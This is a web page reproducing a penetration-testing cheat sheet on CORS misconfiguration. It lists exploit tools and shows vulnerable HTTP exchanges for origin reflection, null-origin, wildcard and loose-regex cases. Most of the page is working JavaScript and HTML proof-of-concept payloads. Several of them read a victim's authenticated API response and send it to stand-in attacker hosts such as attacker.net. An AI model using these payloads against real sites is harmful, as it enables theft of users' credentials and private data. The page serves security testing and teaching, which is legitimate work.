# CORS Misconfiguration

Source page: https://hexbrainai.com/payloads/CORS%20Misconfiguration

## Overview

> A site-wide CORS misconfiguration was in place for an API domain. This allowed an attacker to make cross origin requests on behalf of the user as the application did not whitelist the Origin header and had Access-Control-Allow-Credentials: true meaning we could make requests from our attacker's site using the victim's credentials.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#cors-misconfiguration

## Tools

- s0md3v/Corsy - CORS Misconfiguration Scanner
- chenjj/CORScanner - Fast CORS misconfiguration vulnerabilities scanner
- @honoki/PostMessage - POC Builder
- trufflesecurity/of-cors - Exploit CORS misconfigurations on the internal networks
- omranisecurity/CorsOne - Fast CORS Misconfiguration Discovery Tool

Sources:
- https://github.com/s0md3v/Corsy/
- https://github.com/chenjj/CORScanner
- https://tools.honoki.net/postmessage.html
- https://github.com/trufflesecurity/of-cors
- https://github.com/omranisecurity/CorsOne
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#tools

## Requirements

- BURP HEADER> Origin: https://evil.com
- VICTIM HEADER> Access-Control-Allow-Credential: true
- VICTIM HEADER> Access-Control-Allow-Origin: https://evil.com OR Access-Control-Allow-Origin: null

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#requirements

## Methodology

Usually you want to target an API endpoint. Use the following payload to exploit a CORS misconfiguration on target
https://victim.example.com/endpoint
.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#methodology

## Methodology > Origin Reflection > Vulnerable Implementation

powershell
10 lines
Copy

```
GET /endpoint HTTP/1.1
Host: victim.example.com
Origin: https://evil.com
Cookie: sessionid=... 

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true 

{"[private API key]"}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#vulnerable-implementation

## Methodology > Origin Reflection > Proof Of Concept

This PoC requires that the respective JS script is hosted at
evil.com

javascript
9 lines
Copy

```
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://victim.example.com/endpoint',true); 
req.withCredentials = true;
req.send();

function reqListener() {
    location='//attacker.net/log?key='+this.responseText; 
};
```

or

html
22 lines
Copy

```
<html>
     <body>
         <h2>CORS PoC</h2>
         <div id="demo">
             <button type="button" onclick="cors()">Exploit</button>
         </div>
         <script>
             function cors() {
             var xhr = new XMLHttpRequest();
             xhr.onreadystatechange = function() {
                 if (this.readyState == 4 && this.status == 200) {
                 document.getElementById("demo").innerHTML = alert(this.responseText);
                 }
             };
              xhr.open("GET",
                       "https://victim.example.com/endpoint", true);
             xhr.withCredentials = true;
             xhr.send();
             }
         </script>
     </body>
 </html>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#proof-of-concept

## Methodology > Null Origin > Vulnerable Implementation

It's possible that the server does not reflect the complete
Origin
header but
that the
null
origin is allowed. This would look like this in the server's
response:

ps1
10 lines
Copy

```
GET /endpoint HTTP/1.1
Host: victim.example.com
Origin: null
Cookie: sessionid=... 

HTTP/1.1 200 OK
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true 

{"[private API key]"}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#vulnerable-implementation

## Methodology > Null Origin > Proof Of Concept

This can be exploited by putting the attack code into an iframe using the data
URI scheme. If the data URI scheme is used, the browser will use the
null
origin in the request:

html
11 lines
Copy

```
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" src="data:text/html, <script>
  var req = new XMLHttpRequest();
  req.onload = reqListener;
  req.open('get','https://victim.example.com/endpoint',true);
  req.withCredentials = true;
  req.send();

  function reqListener() {
    location='https://attacker.example.net/log?key='+encodeURIComponent(this.responseText);
   };
</script>"></iframe> 
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#proof-of-concept

## Methodology > XSS on Trusted Origin

If the application does implement a strict whitelist of allowed origins, the
exploit codes from above do not work. But if you have an XSS on a trusted
origin, you can inject the exploit coded from above in order to exploit CORS
again.

ps1
Copy

```
https://trusted-origin.example.com/?xss=<script>CORS-ATTACK-PAYLOAD</script>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#xss-on-trusted-origin

## Methodology > Wildcard Origin without Credentials

If the server responds with a wildcard origin
*
,
the browser does never send
the cookies
. However, if the server does not require authentication, it's still
possible to access the data on the server. This can happen on internal servers
that are not accessible from the Internet. The attacker's website can then
pivot into the internal network and access the server's data without authentication.

powershell
2 lines
Copy

```
* is the only wildcard origin
https://*.example.com is not valid
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#wildcard-origin-without-credentials

## Methodology > Wildcard Origin without Credentials > Vulnerable Implementation

powershell
8 lines
Copy

```
GET /endpoint HTTP/1.1
Host: api.internal.example.com
Origin: https://evil.com

HTTP/1.1 200 OK
Access-Control-Allow-Origin: *

{"[private API key]"}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#vulnerable-implementation

## Methodology > Wildcard Origin without Credentials > Proof Of Concept

javascript
8 lines
Copy

```
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://api.internal.example.com/endpoint',true); 
req.send();

function reqListener() {
    location='//attacker.net/log?key='+this.responseText; 
};
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#proof-of-concept

## Methodology > Expanding the Origin

Occasionally, certain expansions of the original origin are not filtered on the server side. This might be caused by using a badly implemented regular expressions to validate the origin header.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#expanding-the-origin

## Methodology > Expanding the Origin > Vulnerable Implementation (Example 1)

In this scenario any prefix inserted in front of
example.com
will be accepted by the server.

ps1
9 lines
Copy

```
GET /endpoint HTTP/1.1
Host: api.example.com
Origin: https://evilexample.com

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evilexample.com
Access-Control-Allow-Credentials: true 

{"[private API key]"}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#vulnerable-implementation-example-1

## Methodology > Expanding the Origin > Proof of Concept (Example 1)

This PoC requires the respective JS script to be hosted at
evilexample.com

javascript
9 lines
Copy

```
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://api.example.com/endpoint',true); 
req.withCredentials = true;
req.send();

function reqListener() {
    location='//attacker.net/log?key='+this.responseText; 
};
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#proof-of-concept-example-1

## Methodology > Expanding the Origin > Vulnerable Implementation (Example 2)

In this scenario the server utilizes a regex where the dot was not escaped correctly. For instance, something like this:
^api.example.com$
instead of
^api\.example.com$
. Thus, the dot can be replaced with any letter to gain access from a third-party domain.

ps1
9 lines
Copy

```
GET /endpoint HTTP/1.1
Host: api.example.com
Origin: https://apiiexample.com

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://apiiexample.com
Access-Control-Allow-Credentials: true 

{"[private API key]"}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#vulnerable-implementation-example-2

## Methodology > Expanding the Origin > Proof of concept (Example 2)

This PoC requires the respective JS script to be hosted at
apiiexample.com

javascript
9 lines
Copy

```
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://api.example.com/endpoint',true); 
req.withCredentials = true;
req.send();

function reqListener() {
    location='//attacker.net/log?key='+this.responseText; 
};
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CORS%20Misconfiguration/README.md#proof-of-concept-example-2
